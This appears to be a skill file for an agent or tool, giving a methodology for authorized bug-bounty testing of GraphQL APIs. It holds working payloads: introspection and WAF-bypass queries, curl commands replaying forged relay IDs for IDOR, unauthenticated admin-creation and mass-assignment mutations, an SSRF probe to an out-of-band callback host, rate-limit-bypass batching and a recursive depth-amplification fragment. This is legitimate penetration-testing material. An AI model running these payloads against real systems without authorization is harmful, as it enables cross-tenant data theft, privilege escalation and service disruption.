---
name: hunt-graphql
description: 'Hunts GraphQL API vulnerabilities — any /graphql, /api/graphql, /query,
  or /gql endpoint (Apollo, Relay, Hasura, graphene, graphql-ruby, gqlgen, Lighthouse).
  Covers introspection enablement and blind schema recovery (field-suggestion "did you
  mean" probes, clairvoyance brute force, InQL), node()/global relay-ID IDOR and BOLA,
  cross-tenant and mutation IDOR (including AI/LLM features), missing field-level
  authorization and PII exposure, unscoped/unauthenticated sensitive mutations
  (createAdminUser-class auth bypass), mass assignment via input objects, SSRF via a
  URL argument, alias and array batching for brute force and rate-limit bypass, query
  depth/complexity/cost DoS, and REST/GraphQL state-desync. Use when testing a GraphQL
  endpoint, running introspection, enumerating a hidden schema, hunting IDOR/BOLA or
  auth bypass on resolvers, or abusing batching. Activates for {__schema}/{__typename}
  queries, mutation{} authz testing, base64 gid:// IDs, and GraphiQL/playground exposure.

  '
domain: cybersecurity
subdomain: web-application-security
tags:
- GraphQL
- introspection
- IDOR
- BOLA
- broken-object-level-authorization
- mass-assignment
- batching
- query-cost-DoS
- field-level-authz
- mutation-abuse
- bug-bounty
- ATT&CK-T1190
- OWASP-API8
- OWASP-A03
version: 1.0.0
author: 'uphiago (recon-skills, MIT) — re-authored for Hannibal'
license: MIT
mitre_attack:
- T1190
owasp:
- API8:2023-Security-Misconfiguration
- A03:2021-Injection
related_skills:
- hunt-idor
- hunt-auth-bypass
- hunt-ssrf
---
# Hunt: GraphQL API Vulnerabilities

## When to Use

Use this skill when the target exposes a GraphQL endpoint (`/graphql`, `/api/graphql`, `/query`,
`/gql`, or any `POST` with a `{"query":"..."}` body). GraphQL's attack surface is broad and
deep — a single endpoint can expose an entire data model, every mutation, and cross-API state
confusion. The high-value bugs are object-level authorization failures (IDOR/BOLA on
`node(id:)` and relay GIDs), unscoped or unauthenticated sensitive mutations, missing
field-level authz leaking PII, mass assignment through input objects, SSRF via URL arguments,
and batching/cost abuse.

Value is highest where GraphQL mirrors REST functionality (the GraphQL path is often the less
mature, less audited one), on multi-tenant B2B SaaS (cross-tenant traversal = critical), and on
internal/admin schemas accidentally reachable by lower-privilege users. Priority targets:

- Platform APIs where mutations and REST manage the same resources (state-desync)
- B2B SaaS with per-tenant isolation (one tenant reading/writing another = critical)
- Internal/admin GraphQL exposed to low-priv roles
- New AI/LLM and feature mutations shipped without an authorization decorator

**Authorization:** only test in-scope GraphQL endpoints under a written engagement. Several
techniques here are intrusive — **do not run depth/complexity/batching DoS against production**
(it can OOM the origin); demonstrate cost amplification on a small, safe scale and describe the
unbounded impact rather than triggering it. Mutations change state — use only test
accounts/objects you provisioned, and confirm any second tenant/org is in scope.

## Prerequisites

- `curl` + `jq` for query/introspection; Burp + the **InQL** extension for schema mapping.
- `clairvoyance` for blind schema recovery when introspection is disabled.
- Two accounts at different privilege tiers (viewer/member/admin) and, for cross-tenant work,
  two separate orgs.
- `graphql-voyager` for visualizing relationships and spotting ownership/permission mutations.

## The Impact Gate (read first — non-negotiable)

**Introspection alone is informational. A GraphQL claim requires a concrete cross-tenant read,
a mutation-with-impact, or an authz bypass — proven by a body diff.**

**NOT a finding:**
- "The schema is visible" / a successful `__schema` dump with no follow-on access.
- A `200` whose `data` is `null` and whose `errors` say `not authorized` — that's the authz
  working, not a bypass.
- A mutation that returns success but whose effect you never confirmed by re-reading state.

**IS a finding:**
- A query/mutation as User B (or a different tenant) returns/modifies User A's data, confirmed
  by a body diff against B's own baseline.
- An unauthenticated/low-priv call to a sensitive mutation (`createAdminUser`, `runnerUpdate`)
  succeeds and the effect is verifiable.
- A URL argument triggers a confirmed OOB SSRF callback; a cost/batch payload demonstrably
  amplifies work (shown safely, not by taking prod down).

**Workflow:** introspect/enumerate → pick an object/mutation → replay across privilege/tenant
boundaries → diff the response body and re-read state to confirm the effect → only then claim.

## Workflow

### Step 1 — Discover and confirm the endpoint
Spider JS bundles for `gql\``, `ApolloClient`, `operationName`, `GRAPHQL_URI`; probe
`/graphql`, `/api/graphql`, `/v1/graphql`, `/gql`. Any `__schema`/`__typename` response or a
`{"query":...}` POST in Burp confirms GraphQL.

### Step 2 — Test introspection (and bypass if blocked)
```bash
curl -s -X POST https://target.com/graphql -H "Content-Type: application/json" \
  -H "Authorization: Bearer TOKEN" \
  -d '{"query":"{ __schema { queryType { name } types { name fields { name } } } }"}' | jq .
```
If blocked, recover the schema blind:
```graphql
{ unknownField }          # error "Did you mean: realField?" leaks names
{ s: __schema { t: types { n: name } } }   # alias past a __schema WAF rule
```
```bash
clairvoyance -u https://target.com/graphql -H "Authorization: Bearer TOKEN" -w wordlist.txt -o schema.json
```

### Step 3 — Map the schema for risky operations
With InQL/voyager, flag mutations that modify ownership/permissions/membership, mutations that
mirror REST functionality, and any field accepting a URL or a raw ID.

### Step 4 — IDOR / BOLA on node() and relay GIDs
GraphQL global IDs are usually `base64("Type:123")`. Decode, increment, and replay across object
and account boundaries:
```bash
echo -n 'gid://shopify/BillingInvoice/123' | base64    # craft a victim GID
curl -s -X POST https://target.com/graphql -H "Authorization: Bearer USER_B_TOKEN" \
  -H "Content-Type: application/json" \
  -d '{"query":"{ billingDocumentDownload(id:\"gid://shopify/BillingInvoice/VICTIM\"){ url } }"}'
```
Watch nested relations — a top-level `node(id:)` may auth the root object but skip re-auth on its
children (orders, payment methods).

### Step 5 — Authorization boundary testing per mutation
Replay each state-changing mutation as a viewer, then unauthenticated, then as a *different
org's* admin. Sensitive mutations shipped without an authz decorator are the crown jewels:
```graphql
mutation { destroyLlmConversation(input:{id:"VICTIM_CONV_ID"}) { clientMutationId } }
mutation { createAdminUser(input:{email:"x@x.test", role:"ADMIN", password:"P@ss"}) { token } }
```

### Step 6 — Mass assignment via input objects
Send extra fields the client UI never sends — the server often merges the whole input object:
```graphql
mutation { updateUser(input:{id:"SELF_ID", isAdmin:true, verified:true, role:"OWNER"}) { id role } }
```

### Step 7 — SSRF via a URL argument
Any field taking a URL is an SSRF candidate; confirm out-of-band:
```graphql
query { allTicks(source:"http://YOUR_ID.oast.pro/probe") { id } }
```
A callback (carrying the server's IP) confirms it — see hunt-ssrf for cloud-metadata escalation.

### Step 8 — Batching, aliases, and cost (safely)
Aliases call one operation N times in a single request; arrays batch many operations:
```graphql
{ a1: user(id:1){email}  a2: user(id:2){email}  a3: user(id:3){email} }
```
```json
[{"query":"{user(id:1){email}}"},{"query":"{user(id:2){email}}"}]
```
Use these as **recon amplifiers** (enumeration, rate-limit bypass). Whether aliases win a race
depends on the resolver model — concurrent/DataLoader resolvers amplify in one request;
single-threaded ones serialize (combine with parallel HTTP). **Do not** sustain a depth/cost
bomb against prod; note the missing limit instead:
```graphql
fragment F on User { repos { teams { members { ...F } } } }   # depth amplification — describe, don't DoS
```

### Step 9 — REST/GraphQL state-desync
Where a resource is writable via both REST and GraphQL, test non-atomic ordering: revoke via
REST, then re-assert via the equivalent GraphQL mutation, and check whether privilege persists:
```bash
curl -X DELETE https://api.target.com/repos/ORG/REPO/teams/TEAM -H "Authorization: token ADMIN"
curl -X POST https://api.target.com/graphql -H "Authorization: bearer ATTACKER" \
  -d '{"query":"mutation { updateTeamsRepository(input:{repositoryId:\"REPO_ID\", teamId:\"TEAM_ID\", permission:ADMIN}){ clientMutationId } }"}'
curl https://api.target.com/repos/ORG/REPO/teams -H "Authorization: token ADMIN"   # persistent admin?
```

## Bypass Reference

```
# Introspection disabled   field-suggestion errors ("Did you mean")  ·  clairvoyance brute  ·  JS-bundle query strings
# __schema WAF             alias the field: { s: __schema { t: types { n: name } } }
# Depth limiting           fragment-spread recursion to inflate effective depth
# IP rate limiting         array batching / alias amplification / spread across sessions
# Mutation authz           test viewer + unauthenticated + cross-org tokens
# Persisted-query allowlist check fallback to ad-hoc queries on hash mismatch; find dev/staging endpoint
# Query-cost calc          negative args (first:-100) that underflow a leaky-bucket budget
```

## Validation Gate (before reporting)

Confirm all three — the grounding gate:

1. **What can the attacker do now?** A concrete action: read data they shouldn't see, modify
   another user's/tenant's resource, retain privilege after revocation, or invoke a sensitive
   mutation unauthenticated. "The schema is visible" is not enough — state what it unlocks.
2. **What does the victim lose?** A real asset — data confidentiality (cross-tenant PII), access-
   control integrity (persistent admin), or an org security guarantee (removing a team no longer
   revokes access). Tie it to the CIA triad.
3. **Reproducible in 10 minutes from scratch?** The exact query/mutation sequence, run twice. For
   desync/race bugs, confirm it's deterministic (not millisecond-luck); if it needs a tight
   window, document the window and test under low load.

## Key Concepts

| Term | Definition |
|------|-----------|
| **Introspection** | The `__schema`/`__type` meta-query that dumps the full schema — recon, not impact |
| **Relay global ID** | `base64("Type:id")` opaque node ID; decode/increment to test IDOR across boundaries |
| **BOLA** | Broken Object-Level Authorization — resolver fetches by ID without checking ownership |
| **Field-suggestion leak** | "Did you mean X?" errors that enumerate schema names despite introspection off |
| **Alias/array batching** | Calling one or many operations in a single request — enumeration, rate-limit, and race vehicle |
| **Query-cost DoS** | Deeply nested/expensive queries (or batches) that exhaust server resources |

## Tools & Systems

- **InQL / graphql-voyager** — schema mapping and relationship visualization
- **clairvoyance** — blind schema recovery via field-suggestion brute force
- **curl + jq** — manual introspection, IDOR replay, and mutation authz testing
- **Burp Collaborator / interactsh** — OOB confirmation for SSRF-via-argument

## Common Pitfalls

- **Reporting introspection as a vuln.** It's informational on most programs — require a concrete
  cross-tenant read or mutation-with-impact (see the Impact Gate).
- **Trusting a success response.** A mutation returning `success` proves nothing until you re-read
  state and confirm the effect.
- **DoS-ing production.** Depth/cost/batch bombs can OOM the origin — demonstrate amplification
  safely and describe the unbounded case; don't take the target down.
- **Stopping at the root object.** Nested relations under `node(id:)` frequently skip re-auth —
  always traverse children.
- **Assuming alias batching wins races.** Single-threaded resolvers serialize aliases — pair with
  parallel HTTP for actual race exploitation.

## Related Skills & Chains

- **hunt-idor** — `node(id:)` and relay-GID resolvers are IDOR factories; introspect → decode
  type:id → replay across tenants for cross-tenant reads.
- **hunt-auth-bypass** — unscoped/unauthenticated sensitive mutations (`createAdminUser`,
  `runnerUpdate`) are auth bypass by another name; field-suggestion recon finds them.
- **hunt-ssrf** — a URL-accepting argument (`source:`) feeds an SSRF; confirm OOB, then pivot to
  cloud metadata via the SSRF skill.
- This is endpoint/schema-driven recon — drive the hunts from introspection output and JS bundle
  query strings rather than search-engine dorks.

---
*Adapted under MIT from the `recon-skills` project (github.com/uphiago/recon-skills),
re-authored into Hannibal's skill format. Methodology synthesized from public bug-bounty
disclosures (incl. H1 #489146, #2207248, #1066203, #1864188; GitLab CVE-2023-2478); see the
source repo for the full report citations.*
